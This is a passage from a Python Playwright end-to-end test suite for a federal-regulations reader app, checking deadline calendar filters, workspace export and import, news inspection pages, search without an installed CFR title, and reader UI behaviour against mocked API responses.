            page.evaluate("document.activeElement.dataset.calKind"), "effective_date")
        # Reset clears every filter and restores the grid.
        page.click("[data-cal-reset]")
        page.wait_for_selector(".cal-grid td[data-day='2026-09-30']", timeout=15000)
        self.assertEqual(page.evaluate("location.hash"), "#/calendar")
        # A title with no deadlines in the window narrows to the same filtered empty state.
        page.fill("[data-cal-filter='title']", "40")
        page.press("[data-cal-filter='title']", "Enter")
        page.wait_for_selector(".cal-filtered", timeout=15000)
        self.assertEqual(page.evaluate("location.hash"), "#/calendar?title=40")
        page.click("[data-cal-reset]")
        page.wait_for_selector(".cal-grid td[data-day='2026-09-30']", timeout=15000)
        # Every control writes through replaceState: the history stack never grows.
        self.assertEqual(page.evaluate("history.length"), history_before)
        self.assert_no_external_requests()

    def test_calendar_scope_preset_narrows_to_installed_titles(self):
        page = self.open_page("/calendar?preset=installed", ".cal-grid td[data-day='2026-09-30']")
        self.assertEqual(
            page.evaluate("location.hash"), "#/calendar?preset=installed")
        # The seeded deadlines all cite installed titles, so they survive the preset.
        self.assertGreaterEqual(page.locator("td[data-day='2026-09-30'] .cal-pill").count(), 1)
        page.click("[data-cal-preset='installed']")
        page.wait_for_function("() => location.hash === '#/calendar'", timeout=15000)
        self.assertGreaterEqual(page.locator("td[data-day='2026-09-30'] .cal-pill").count(), 1)
        self.assert_no_external_requests()

    def test_calendar_scope_preset_follows_workspace_pins(self):
        import json as _json
        # One workspace pins 29 CFR 42.1; only the effective-date event cites that part.
        workspace = {"id": "ws_cal", "name": "Calendar pins", "description": "", "tags": [],
                     "sections": [{"tier": "cfr", "title": 29, "id": "42.1", "label": "§ 42.1"}]}
        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        seeded = _json.dumps(_json.dumps([workspace]))
        page.add_init_script(
            "try{localStorage.setItem('framework_projects_v1', " + seeded + ")}catch(e){}")
        page.goto(f"{ENV.base_url}/#/calendar?view=radar&preset=workspaces")
        page.wait_for_selector("[data-cal-bucket='days30'] .cal-radar-row", timeout=15000)
        self.assertEqual(
            page.locator("[data-cal-bucket='days30'] .cal-radar-row").count(), 1)
        self.assertIn("Sep 30, 2026", page.locator("[data-cal-bucket='days30']").inner_text())
        # The inspection filing cites no CFR part, so the pinned scope drops it.
        self.assertEqual(
            page.locator("[data-cal-bucket='days90'] .cal-radar-row").count(), 0)
        self.assertIn("Nothing due in days 31–90", page.locator("[data-cal-bucket='days90']").inner_text())
        # Dropping the preset brings the whole window back.
        page.click("[data-cal-preset='workspaces']")
        page.wait_for_selector("[data-cal-bucket='days90'] .cal-radar-row", timeout=15000)
        self.assertEqual(
            page.evaluate("location.hash"), "#/calendar?view=radar")
        self.assert_no_external_requests()

    def test_calendar_scope_preset_with_no_installed_title(self):
        # Scope means "deadlines that cite a title installed here": with none installed,
        # the preset narrows to nothing and its Reset control clears it.
        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        page.route("**/api/titles", lambda route: route.fulfill(
            status=200, content_type="application/json", body='[]'))
        page.goto(f"{ENV.base_url}/#/calendar?preset=installed")
        page.wait_for_selector(".cal-filtered", timeout=15000)
        self.assertIn("No deadlines match these filters", page.inner_text(".cal-filtered"))
        page.click("[data-cal-reset]")
        page.wait_for_selector(".cal-grid td[data-day]", timeout=15000)
        self.assertEqual(page.evaluate("location.hash"), "#/calendar")
        self.assert_no_external_requests()

    def test_calendar_nav_pill_counts_deadlines_closing_in_a_week(self):
        import json as _json
        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        body = {
            "reference_date": "2026-09-15",
            "closing_7d": 3,
            "closing_30d": 5,
            "upcoming": [{
                "id": "fr:2026-20001:comment_deadline:2026-09-18",
                "date": "2026-09-18",
                "title": "Hazard Communication: Proposed Amendments",
                "agency": "osha",
                "document_number": "2026-20001",
                "citation": "91 FR 60123",
            }],
        }
        page.route("**/api/calendar/summary", lambda route: route.fulfill(
            status=200, content_type="application/json", body=_json.dumps(body)))
        page.goto(f"{ENV.base_url}/#/")
        page.wait_for_selector("#ar-calendar-pill:not([hidden])", timeout=15000)
        self.assertEqual(page.inner_text("#ar-calendar-pill"), "3")
        self.assertIn(
            "3 deadlines closing in 7 days",
            page.get_attribute('a[data-target="calendar"]', "aria-label") or "",
        )
        # The route change into the calendar refreshes the count; zero hides the pill.
        body["closing_7d"] = 0
        body["closing_30d"] = 1
        page.evaluate("window.location.hash = '#/calendar'")
        page.wait_for_selector(".cal-front .cal-grid", timeout=15000)
        page.wait_for_selector("#ar-calendar-pill", state="hidden", timeout=15000)
        self.assertEqual(page.get_attribute('a[data-target="calendar"]', "aria-label"), "Calendar")
        self.assert_no_external_requests()

    def test_home_upcoming_deadlines_card(self):
        import json as _json
        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        rows = [{
            "id": f"fr:2026-2000{n}:comment_deadline:2026-09-{18 + n}",
            "date": f"2026-09-{18 + n}",
            "title": f"Proposed rule {n}",
            "agency": "osha",
            "document_number": f"2026-2000{n}",
            "citation": f"91 FR 6012{n}",
        } for n in range(1, 5)]
        page.route("**/api/calendar/summary", lambda route: route.fulfill(
            status=200, content_type="application/json",
            body=_json.dumps({
                "reference_date": "2026-09-15",
                "closing_7d": 4,
                "closing_30d": 4,
                "upcoming": rows,
            })))
        page.goto(f"{ENV.base_url}/#/")
        page.wait_for_selector("#hm-deadlines .hm-trail-row", timeout=15000)
        links = page.locator("#hm-deadlines .hm-trail-row")
        self.assertEqual(links.count(), 3)
        self.assertIn("Proposed rule 1", links.nth(0).inner_text())
        self.assertIn("Sep 19", links.nth(0).inner_text())
        self.assertIn("Closes in 4 days", links.nth(0).inner_text())
        self.assertIn("OSHA", links.nth(0).inner_text())
        links.nth(1).click()
        page.wait_for_selector(".cal-front .cal-grid", timeout=15000)
        self.assertEqual(page.evaluate("location.hash"), "#/calendar?date=2026-09-20")
        self.assert_no_external_requests()

        empty = self.context.new_page()
        empty.clock.set_fixed_time(FROZEN)
        empty.route("**/api/calendar/summary", lambda route: route.fulfill(
            status=200, content_type="application/json",
            body=_json.dumps({
                "reference_date": "2026-09-15",
                "closing_7d": 0,
                "closing_30d": 0,
                "upcoming": [],
            })))
        with empty.expect_response("**/api/calendar/summary"):
            empty.goto(f"{ENV.base_url}/#/")
        empty.wait_for_selector("#hm-news", timeout=15000)
        self.assertEqual(empty.locator("#hm-deadlines").count(), 0)
        self.assert_no_external_requests()

    def test_secondary_drawer_scoped_to_legal_frameworks_and_home_updates(self):
        import json as _json
        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        # Simulate an outdated Title 29 edition in /api/library so Home surfaces the Updates Radar
        def _stale_library(route):
            resp = route.fetch()
            data = _json.loads(resp.text())
            for row in data.get("titles", []):
                if row.get("title") == 29:
                    row["latest"] = "2026-09-14"
            route.fulfill(status=200, content_type="application/json", body=_json.dumps(data))
        page.route("**/api/library", _stale_library)
        page.goto(f"{ENV.base_url}/#/")
        page.wait_for_selector(".hm-updates.is-attention", timeout=15000)
        self.assertIn("29 CFR", page.inner_text(".hm-updates.is-attention"))
        self.assertIn("Update", page.inner_text(".hm-updates.is-attention"))
        # Main pages keep the secondary framework drawer closed
        for route_hash, ready in [("#/", ".hm"), ("#/projects", ".proj-page"), ("#/news", "#news-q"), ("#/library", ".lib-front"), ("#/settings", ".settings-front")]:
            page.goto(f"{ENV.base_url}/{route_hash}")
            page.wait_for_selector(ready, timeout=15000)
            self.assertTrue(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"), f"drawer should be closed on {route_hash}")
        # Federal framework views (Start page, Part TOC, Section Reader, and FR/U.S.C. Corpus) open the secondary drawer
        for route_hash, ready in [("#/title/29/", ".ts-front"), ("#/title/29/part/1910", ".toc-groups-wrap"), ("#/title/29/section/1910.135", ".reg-body"), ("#/corpus/federal-register/US/FR/", ".resolver-card")]:
            page.goto(f"{ENV.base_url}/{route_hash}")
            page.wait_for_selector(ready, timeout=15000)
            self.assertTrue(page.evaluate("document.documentElement.classList.contains('in-framework')"), f"in-framework missing on {route_hash}")
            self.assertFalse(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"), f"drawer should be open on {route_hash}")
        self.assert_no_external_requests()

    def test_command_palette(self):
        page = self.open_page("/", "#search")
        page.click("#search")
        page.keyboard.type(">")
        page.wait_for_selector("#search-dropdown.is-open:not([hidden])", timeout=15000)
        page.wait_for_timeout(260)
        self.assertIn("Go to", page.inner_text("#search-dropdown"))
        self.assertTrue(page.evaluate("document.body.classList.contains('search-open')"))
        # Palette is centered horizontally and vertically over #main-stage
        geom = page.evaluate("""() => {
            const st = document.getElementById('main-stage').getBoundingClientRect();
            const dd = document.getElementById('search-dropdown').getBoundingClientRect();
            const sc = document.getElementById('main-search-scrim').getBoundingClientRect();
            return {
                dx: Math.abs((dd.left + dd.width / 2) - (st.left + st.width / 2)),
                dy: Math.abs((dd.top + dd.height / 2) - (st.top + st.height / 2)),
                height: dd.height,
                scrimLeft: sc.left,
                stageLeft: st.left,
            };
        }""")
        self.assertLessEqual(geom["dx"], 2)
        self.assertLessEqual(geom["dy"], 2)
        self.assertGreaterEqual(geom["height"], 380)
        self.assertLessEqual(abs(geom["scrimLeft"] - geom["stageLeft"]), 2)
        page.click("#main-search-scrim", position={"x": 20, "y": 20})
        page.wait_for_selector("#search-dropdown[hidden]", timeout=15000, state="attached")
        self.assertFalse(page.evaluate("document.body.classList.contains('search-open')"))
        self.assert_no_external_requests()

    def test_sidebar_collapse_locks_icon_coordinates(self):
        page = self.open_page("/library", "#activity-rail")
        def icon_boxes():
            return page.evaluate("""() => {
                const pick = sel => {
                    const r = document.querySelector(sel).getBoundingClientRect();
                    return { x: r.x, y: r.y };
                };
                return {
                    home: pick('#activity-rail a[data-target="overview"] .icon'),
                    library: pick('#activity-rail a[data-target="library"] .icon'),
                    settings: pick('#activity-rail a[data-target="settings"] .icon'),
                    sepContent: getComputedStyle(document.querySelector('#activity-rail .ar-sec-head'), '::after').content,
                };
            }""")
        before = icon_boxes()
        page.click("#nav-toggle")
        page.wait_for_function("document.documentElement.classList.contains('rail-compact')", timeout=5000)
        page.wait_for_timeout(320)
        after = icon_boxes()
        for key in ("home", "library", "settings"):
            self.assertLessEqual(abs(before[key]["x"] - after[key]["x"]), 0.5, f"{key} icon X shifted")
            self.assertLessEqual(abs(before[key]["y"] - after[key]["y"]), 0.5, f"{key} icon Y shifted")
        self.assertEqual(after["sepContent"], '"-"')
        page.click("#nav-toggle")
        page.wait_for_function("!document.documentElement.classList.contains('rail-compact')", timeout=5000)
        self.assert_no_external_requests()

    def test_env_modal_from_settings(self):
        page = self.open_page("/settings", "[data-open-env]")
        self.assertTrue(page.locator("#env-modal").get_attribute("hidden") is not None)
        page.click("[data-open-env]")
        page.wait_for_selector("#env-modal:not([hidden])", timeout=15000)
        page.keyboard.press("Escape")
        page.wait_for_selector("#env-modal[hidden]", timeout=15000, state="attached")
        self.assert_no_external_requests()

    def test_pin_popover(self):
        page = self.open_page("/section/1910.135", "#btn-pin")
        page.click("#btn-pin")
        page.wait_for_selector("#pin-pop:not([hidden])", timeout=15000)
        self.assertGreater(page.locator("#pin-pop input").count(), 0)
        self.assert_no_external_requests()

    def test_transfer_dock_hidden_without_jobs(self):
        page = self.open_page("/", "#transfer-dock", state="attached")
        self.assertIsNotNone(page.locator("#transfer-dock").get_attribute("hidden"))
        self.assert_no_external_requests()

    def test_chat_panel_toggle(self):
        page = self.open_page("/section/1910.135", "#chat-toggle")
        page.click("#chat-toggle")
        page.wait_for_selector("#chat:not([hidden])", timeout=15000)
        page.click("#chat-close")
        page.wait_for_selector("#chat[hidden]", timeout=15000, state="attached")
        self.assert_no_external_requests()

    def test_projects_page_and_pin_roundtrip(self):
        page = self.open_page("/section/1910.135", "#btn-pin")
        page.click("#btn-pin")
        page.wait_for_selector("#pin-pop:not([hidden]) input", timeout=15000)
        page.fill("#pin-pop input", "Helmet audit")
        page.keyboard.press("Enter")
        page.goto(f"{ENV.base_url}/#/projects")
        page.wait_for_selector("text=Helmet audit", timeout=15000)
        self.assert_no_external_requests()

    def test_workspace_export_import_roundtrip(self):
        import json as _json
        import tempfile

        seeded = [{
            "id": "ws-export-1",
            "name": "PPE Roundtrip",
            "description": "Export/import verification workspace",
            "tags": ["ppe"],
            "created_at": "2026-09-15T12:00:00Z",
            "updated_at": "2026-09-15T12:00:00Z",
            "sections": [{
                "title": 29,
                "id": "1910.135",
                "label": "§ 1910.135",
                "part": "1910",
                "tier": "federal-reg",
                "jurisdiction": "US",
                "note": "Check ANSI Z89.1 compliance.",
                "edition": "2026-09-15",
                "source_status": "installed",
                "clips": [{
                    "id": "clip-1",
                    "urri": "us:cfr:29:1910.135:a",
                    "cite": "29 C.F.R. § 1910.135(a)",
                    "excerpt": "Protective helmet requirements.",
                    "footnotes": ["fn-1"],
                    "edition": "2026-09-15",
                    "fetched_at": "2026-09-15T12:00:00Z",
                    "source_url": "https://www.ecfr.gov/current/title-29/section-1910.135",
                    "clipped_at": "2026-09-15T12:00:00Z",
                }],
            }],
            "tab_groups": [{
                "id": "tg1",
                "name": "PPE Tabs",
                "tabs": [{"route": "#/title/29/section/1910.135", "label": "§ 1910.135"}],
            }],
        }]
        self.context.add_init_script(
            f"try{{localStorage.setItem('framework_projects_v1', {_json.dumps(_json.dumps(seeded))})}}catch(e){{}}"
        )
        page = self.open_page("/projects/ws-export-1", "[data-proj-act='export-one']")
        with tempfile.TemporaryDirectory() as tmpdir:
            dest = Path(tmpdir) / "ppe-roundtrip.json"
            with page.expect_download() as dl_info:
                page.click("[data-proj-act='export-one']")
            dl_info.value.save_as(str(dest))

            workspaces_store.clear()
            fresh_ctx = ENV.browser.new_context(
                viewport=DESKTOP, device_scale_factor=1, reduced_motion="reduce")
            self.addCleanup(fresh_ctx.close)
            watch_policy_violations(self, fresh_ctx)
            fresh_ctx.route("**/*", lambda route: route.continue_()
                            if route.request.url.startswith((ENV.base_url, "data:")) else route.abort())
            fresh = fresh_ctx.new_page()
            fresh.clock.set_fixed_time(FROZEN)
            fresh.goto(f"{ENV.base_url}/#/projects")
            fresh.wait_for_selector("#projects-import", timeout=15000, state="attached")
            fresh.locator("#projects-import").set_input_files(str(dest))
            fresh.wait_for_selector("text=PPE Roundtrip", timeout=15000)

            imported = fresh.evaluate("() => JSON.parse(localStorage.getItem('framework_projects_v1') || '[]')")
            self.assertEqual(len(imported), 1)
            ws = imported[0]
            self.assertEqual(ws["name"], "PPE Roundtrip")
            self.assertEqual(ws["sections"][0]["note"], "Check ANSI Z89.1 compliance.")
            self.assertEqual(len(ws["sections"][0]["clips"]), 1)
            self.assertEqual(ws["sections"][0]["clips"][0]["cite"], "29 C.F.R. § 1910.135(a)")
            self.assertEqual(ws["sections"][0]["clips"][0]["edition"], "2026-09-15")
            self.assertEqual(ws["tab_groups"], seeded[0]["tab_groups"])
        self.assert_no_external_requests()

    def test_news_page_masthead_and_tabs(self):
        page = self.open_page("/news", "#news-q")
        text = page.inner_text("#view")
        self.assertIn("Final Rules", text)
        self.assertIn("Enforcement", text)
        self.assert_no_external_requests()

    def test_news_inspection_case_file_and_popover_link(self):
        # 1. Reader activity popover on § 1910.134 routes enforcement links in-app (#/news/inspection/{id})
        # and displays Stage 2 enforcement citation stats + top paragraph cues.
        page = self.open_page("/title/29/section/1910.134", "#btn-news-activity:not([hidden])")
        page.click("#btn-news-activity")
        page.wait_for_selector("#news-pop:not([hidden]) a[href='#/news/inspection/307000001']", timeout=15000)
        self.assertIn("1 citation", page.inner_text("#news-pop").lower())
        page.click("#news-pop a[href='#/news/inspection/307000001']")
        page.wait_for_selector(".ins-front .ins-table", timeout=15000)
        text = page.inner_text("#view")
        self.assertIn("Acme Foundry", text)
        self.assertIn("1910.134(a)(1)", text)
        self.assertIn("$25,000", text)
        # 2. Direct inspection route for multi-citation case (306953084) shows paragraph-parsed standards
        # and Stage 4 Case File Clip to Workspace persists into framework_projects_v1.
        page.goto(f"{ENV.base_url}/#/news/inspection/306953084")
        page.wait_for_selector(".ins-front .ins-table", timeout=15000)
        case_text = page.inner_text("#view")
        self.assertIn("1910.1030(g)(2)(ii)(A)", case_text)
        self.assertIn("1926.501(b)(13)", case_text)
        page.click("[data-ins-act='clip']")
        clipped = page.evaluate("""() => {
          const list = JSON.parse(localStorage.getItem('framework_projects_v1') || '[]');
          return list.some(p => (p.cases || []).some(c => c.activity_nr === 306953084));
        }""")
        self.assertTrue(clipped)
        # 3. Typing `dol: amazon` in Cmd-K search fires zero /api/news/dol/search requests while typing.
        dol_reqs = []
        page.route("**/api/news/dol/search*", lambda route: (dol_reqs.append(route.request.url), route.fulfill(
            status=200, content_type="application/json",
            body='{"mode":"employer","query":"amazon","results":[],"count":0,"offset":0,"limit":25,"has_more":false,"cached":false}'
        )))
        page.fill("#search", "dol: amazon")
        page.wait_for_selector("#search-dropdown .sd-dol-hint", timeout=5000)
        self.assertEqual(dol_reqs, [])
        page.press("#search", "Enter")
        page.wait_for_function("() => location.hash.includes('dol_q=amazon')", timeout=5000)
        self.assert_no_external_requests()

    def test_first_run_profile_picker_when_empty(self):
        import json as _json
        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)
        page.route("**/api/titles", lambda route: route.fulfill(
            status=200, content_type="application/json", body=_json.dumps([])))
        page.goto(f"{ENV.base_url}/#/")
        page.wait_for_selector(".welcome-card[data-profile='safety']", timeout=15000)
        self.assertIn("What do you work in?", page.inner_text("#view"))
        self.assertEqual(page.inner_text("#title-select-num"), "Federal")
        self.assertTrue(page.locator("#search").is_disabled())
        self.assertTrue(page.locator("#chat-toggle").is_disabled())
        # Cross-title verticals like News remain reachable before any title is installed.
        page.goto(f"{ENV.base_url}/#/news")
        page.wait_for_selector("#news-q", timeout=15000)
        # Returning to `/` shows the picker again, and picking a profile queues its download.
        page.route("**/api/library/download", lambda route: route.fulfill(
            status=200, content_type="application/json",
            body=_json.dumps({"id": 1, "title": 21, "kind": "title", "target": None,
                              "label": "Title 21", "state": "queued", "phase": "Waiting",
                              "done": None, "total": None, "error": None})))
        page.route("**/api/library/jobs", lambda route: route.fulfill(
            status=200, content_type="application/json",
            body=_json.dumps({"current": {"id": 1, "title": 21, "kind": "title",
                                          "label": "Title 21", "state": "running",
                                          "phase": "Downloading text", "done": 1000, "total": 2000},
                              "queued": [], "recent": []})))
        page.goto(f"{ENV.base_url}/#/")
        page.wait_for_selector(".welcome-card[data-profile='food-drugs']", timeout=15000)
        page.click(".welcome-card[data-profile='food-drugs']")
        page.wait_for_selector("#welcome-job-slot .welcome-progress", timeout=15000)
        self.assertIn("Title 21", page.inner_text("#welcome-job-slot"))
        self.assert_no_external_requests()

    def test_home_and_search_without_a_cfr_title(self):
        """FT-02: no CFR title, but the U.S. Code and the Federal Register are installed. Home
        and search stay open and search every other framework; chat (title-scoped on the
        server) stays off, and only the CFR reader routes show the profile picker."""
        import json as _json
        page = self.context.new_page()
        page.clock.set_fixed_time(FROZEN)

        def fulfill(body):
            return lambda route: route.fulfill(status=200, content_type="application/json", body=_json.dumps(body))

        page.route("**/api/titles", fulfill([]))
        page.route("**/api/titles/snapshot", fulfill({"ai_configured": False, "titles": []}))
        page.route("**/api/frameworks", fulfill(
            {"cfr": 0, "usc": 1, "constitution": False, "plaw": False, "agenda": False, "fr": True}))
        page.route("**/api/usc/titles", fulfill({"titles": [{"title": 4, "title_name": "Flag and Seal"}]}))
        searches: list[str] = []

        def search(route):
            searches.append(route.request.url)
            route.fulfill(status=200, content_type="application/json", body=_json.dumps({
                "query": "flag", "title": "all", "total": 0, "results": [], "ms": 1,
                "usc": {"installed": True, "total": 1, "results": [
                    {"id": "1", "heading": "Flag; stripes and stars", "status": None, "usc_title": 4,
                     "snippet": "The \x02flag\x03 of the United States"}]},
                "fr": {"installed": True, "total": 0, "results": []},
                "constitution": {"installed": False, "total": 0, "results": []},
                "plaw": {"installed": False, "total": 0, "results": []},
                "agenda": {"installed": False, "total": 0, "results": []},
            }))

        page.route("**/api/search?*", search)
        page.goto(f"{ENV.base_url}/#/")
        page.wait_for_selector(".hm-hero", timeout=15000)
        self.assertEqual(page.locator(".welcome").count(), 0)
        self.assertFalse(page.locator("#search").is_disabled())
        # Ask Claude is available with any installed framework (usc + fr here), not only a CFR title.
        self.assertFalse(page.locator("#chat-toggle").is_disabled())

        # The topbar typeahead lists the other frameworks instead of asking for Title 29.
        page.fill("#search", "flag")
        page.wait_for_selector("#search-dropdown .sd-item[data-ref-tier='usc']", timeout=5000)
        self.assertIn("4 U.S.C. § 1", page.inner_text("#search-dropdown"))

        page.press("#search", "Escape")
        page.goto(f"{ENV.base_url}/#/search?q=flag")
        page.wait_for_selector("[data-fwgroup='usc']", timeout=15000)
        self.assertEqual(page.locator(".search-fw [data-sfw='cfr']").count(), 0)
        self.assertEqual(page.locator("[data-fwgroup='cfr']").count(), 0)
        self.assertIn("1 result across 2 frameworks", page.inner_text("#search-count-slot"))
        self.assertTrue(searches and all("title=all" in u for u in searches), searches)

        # A CFR reader route still asks for a CFR title, and says the rest is on Home.
        page.goto(f"{ENV.base_url}/#/section/1910.134")
        page.wait_for_selector(".welcome-card[data-profile='safety']", timeout=15000)
        self.assertIn("No CFR title is installed yet", page.inner_text(".welcome-head"))
        self.assert_no_external_requests()

    def test_ui_standardization_regressions(self):
        # 1. Search segmented controls use reset styles (no native button border/fill).
        page = self.open_page("/search?q=hazard&scope=all", ".search-view-toggle button")
        btn_style = page.evaluate("""() => {
          const btns = [...document.querySelectorAll('.search-view-toggle button')];
          return btns.map(b => {
            const cs = getComputedStyle(b);
            return { text: b.textContent.trim(), border: cs.borderTopWidth, bg: cs.backgroundColor };
          });
        }""")
        self.assertEqual(len(btn_style), 2)
        for b in btn_style:
            self.assertEqual(b["border"], "0px", f"unexpected native border on {b}")
        self.assertNotEqual(btn_style[0]["bg"], btn_style[1]["bg"])

        # 2. News category tabs stay on one line on desktop (the tray scrolls, never truncates).
        page.goto(f"{ENV.base_url}/#/news")
        page.wait_for_selector(".news-tabs button", timeout=15000)
        news_overflow = page.evaluate("""() => {
          const seg = document.querySelector('.news-tabs');
          const btns = [...seg.querySelectorAll('button')];
          return { count: btns.length, singleLine: btns[0].getBoundingClientRect().top === btns[btns.length - 1].getBoundingClientRect().top };
        }""")
        self.assertEqual(news_overflow["count"], 7)
        self.assertTrue(news_overflow["singleLine"], "news tabs wrapped onto a second row")

        # 3. Workspaces label consistency in primary sidebar and page heading (drawer stays retracted on main pages).
        page.goto(f"{ENV.base_url}/#/projects")
        page.wait_for_selector(".proj-page h1", timeout=15000)
        self.assertEqual(page.inner_text(".proj-page h1"), "Workspaces")
        self.assertEqual(page.locator('#activity-rail [data-target="projects"]').get_attribute("data-tip"), "Workspaces")
        self.assertTrue(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"))

        # 4. Library page keeps secondary drawer retracted and displays suite status cleanly.
        page.goto(f"{ENV.base_url}/#/library")
        page.wait_for_selector(".lib-front .lib-corpus-row", timeout=15000)
        self.assertTrue(page.evaluate("document.documentElement.classList.contains('drawer-retracted')"))
        self.assert_no_external_requests()

    def test_dark_newsroom_and_multijurisdiction_ui(self):
        # 1. Dark-mode-only obsidian lock: no theme toggle and #070708 canvas void.
        page = self.open_page("/", ".hm-hero")
        self.assertEqual(page.locator("#theme-toggle").count(), 0)
        bg = page.evaluate("getComputedStyle(document.body).backgroundColor")
        self.assertEqual(bg, "rgb(7, 7, 8)")

        # 2. The peer library shelf shows every tier with its semantic tier cue.
        self.assertGreaterEqual(page.locator(".hm-sys-card[data-ref-tier='cfr']").count(), 1)
        self.assertGreaterEqual(page.locator(".hm-sys-card[data-ref-tier='fr']").count(), 1)
        self.assertGreaterEqual(page.locator(".hm-sys-card[data-ref-tier='usc']").count(), 1)

        # 3. Searchable Federal Framework Switcher + #/corpus/ routing (CFR, FR, U.S.C. — no State).
        page.locator("#title-select").click()
        page.wait_for_selector("#title-pop:not([hidden])", timeout=5000)
        self.assertGreaterEqual(page.locator(".tm-group[data-ref-tier='cfr']").count(), 1)
        self.assertGreaterEqual(page.locator(".tm-group[data-ref-tier='fr']").count(), 1)
        self.assertGreaterEqual(page.locator(".tm-group[data-ref-tier='usc']").count(), 1)
        self.assertEqual(page.locator(".tm-group[data-ref-tier='state']").count(), 0)
        page.goto(f"{ENV.base_url}/#/corpus/federal-register/US/FR/")
        page.wait_for_selector(".resolver-card[data-ref-tier='fr']", timeout=5000)
        self.assertIn("Federal Register", page.inner_text(".resolver-card"))
        self.assertEqual(page.inner_text("#title-select-num").strip(), "FR")

        # 4. Reference Ledger popover (#btn-refs-ledger) and 9-tier colors on a section with xrefs.
        page.goto(f"{ENV.base_url}/#/title/29/section/1910.120")
        page.wait_for_selector("#btn-refs-ledger:not([hidden])", timeout=10000)
        page.locator("#btn-refs-ledger").click()
        page.wait_for_selector("#cite-pop[data-ref-tier]:not([hidden])", timeout=5000)
        self.assertGreaterEqual(page.locator("#cite-pop .refs-ledger-group").count(), 1)

        # 5. Subject Workspaces housing nested Action Projects.
        page.goto(f"{ENV.base_url}/#/projects")
        page.wait_for_selector(".proj-page [data-proj-act='new']", timeout=5000)
        page.locator(".proj-page [data-proj-act='new']").first.click()
        page.wait_for_selector("#proj-task-input", timeout=5000)
        page.fill("#proj-task-input", "Verify GHS SDS binders")
        page.locator("[data-proj-act='task-add']").click()
        page.wait_for_selector(".proj-task-row", timeout=5000)
        self.assertIn("Verify GHS SDS binders", page.inner_text(".proj-task-list"))
        self.assertEqual(page.inner_text(".proj-task-status"), "Open")
        page.locator(".proj-task-status").click()
        self.assertEqual(page.inner_text(".proj-task-status"), "In progress")

        # 6. Editorial Part TOC: hairline subpart accordions, quick-jump pills on collapse, live filter, split launch.
        page.goto(f"{ENV.base_url}/#/title/29/part/1910")
        page.wait_for_selector(".cfr-subpart-desk .cfr-sec-row", timeout=5000)
        self.assertIn("29 CFR", page.inner_text(".doc-kicker"))
        self.assertIn("TITLE 29 · PART 1910", page.inner_text(".const-title-eyebrow"))
        self.assertIn("Occupational Safety and Health Standards", page.inner_text(".const-title-name"))
        self.assertEqual(page.locator(".toc-atlas").count(), 0)
        self.assertEqual(page.locator(".toc-map-bar").count(), 0)
        self.assertEqual(page.locator("[data-toc-view]").count(), 0)
        self.assertGreaterEqual(page.locator(".cfr-subpart-desk").count(), 2)
        total_rows = page.locator(".cfr-sec-row").count()
        self.assertGreaterEqual(total_rows, 4)
        # Collapse all reveals quick-jump pills; expand all restores expanded accordions.
        fold_btn = page.locator("[data-part-fold-all]")
        self.assertEqual(fold_btn.inner_text().strip(), "Collapse all")
        fold_btn.click()
        self.assertEqual(fold_btn.inner_text().strip(), "Expand all")
        self.assertEqual(page.locator(".cfr-subpart-desk.is-collapsed").count(), page.locator(".cfr-subpart-desk").count())
        self.assertGreaterEqual(page.locator(".cfr-subpart-desk.is-collapsed .const-ch-pill").count(), 1)
        fold_btn.click()
        self.assertEqual(page.locator(".cfr-subpart-desk.is-collapsed").count(), 0)
        # Live filter narrows rows and restores all when cleared.
        page.fill("#part-toc-filter", "respiratory")
        self.assertEqual(page.locator(".cfr-sec-row:not([hidden])").count(), 1)
        page.wait_for_selector(".cfr-sec-row:not([hidden])", state="visible", timeout=5000)
        self.assertIn("1910.134", page.locator(".cfr-sec-row:not([hidden])").text_content())
        page.fill("#part-toc-filter", "")
        self.assertEqual(page.locator(".cfr-sec-row:not([hidden])").count(), total_rows)
        # Hovering the row reveals Side-by-side and clicking it opens the split pane.
        page.locator(".cfr-sec-row[data-sec-id='1910.120']").hover()
        page.locator("[data-toc-split='1910.120']").click()
        page.wait_for_selector(".main-stage.is-split #split-pane .split-body", timeout=5000)
        page.locator("[data-split-act='close']").click()

        page.goto(f"{ENV.base_url}/#/title/40/part/261/full")
        page.wait_for_selector("#btn-part-refs-ledger:not([hidden])", timeout=10000)
        self.assertIn("40 CFR", page.inner_text(".doc-kicker"))
        self.assertGreaterEqual(page.locator(".full-section-head.has-tier-bar[data-ref-tier='cfr']").count(), 1)
        page.locator("#btn-part-refs-ledger").click()
        page.wait_for_selector("#cite-pop[data-ref-tier]:not([hidden])", timeout=5000)

        page.goto(f"{ENV.base_url}/#/title/29/")
        page.wait_for_selector(".cfr-ts-head", timeout=5000)
        self.assertGreaterEqual(page.locator(".cfr-ts-dir .cfr-ch-desk").count(), 1)
        self.assertGreaterEqual(page.locator("#ts-almanac.is-collapsed").count(), 1)
        self.assertIn("29 CFR", page.inner_text(".cfr-ts-head .doc-kicker"))
        self.assert_no_external_requests()

    def test_secondary_reader_and_ref_launch(self):
        page = self.open_page("/title/29/section/1910.120", ".reg-body a.xref[href*='1910.134']")

        # 1. Plain-clicking a referenced CFR link keeps the main reader in place
        #    and prompts to open side-by-side or in an in-app reader tab.
        page.locator(".reg-body a.xref[href*='1910.134']").first.click()
        page.wait_for_selector("#cite-pop:not([hidden])", timeout=5000)
        self.assertIn("#/title/29/section/1910.120", page.url)
        split_btn = page.locator("#cite-pop [data-peek-split]")
        tab_btn = page.locator("#cite-pop [data-peek-tab]")
        self.assertEqual(split_btn.count(), 1)
        self.assertEqual(tab_btn.count(), 1)

        # Open in an in-app main reader tab (#main-tabs shows both tabs).
        tab_btn.click()
        page.wait_for_function("() => location.hash.includes('/title/29/section/1910.134')", timeout=5000)
        page.wait_for_function("() => document.querySelectorAll('#main-tabs .reader-tab').length === 2", timeout=5000)
        self.assertEqual(page.locator("#main-tabs .reader-tab").count(), 2)
        # Switch back to tab 1 (§ 1910.120).
        page.locator("#main-tabs [data-tab-switch]").first.click()
        page.wait_for_function("() => location.hash.includes('/title/29/section/1910.120')", timeout=5000)

        # 2. Clicking a reference -> "Open side-by-side" opens tabbed secondary reader (#split-tabs).
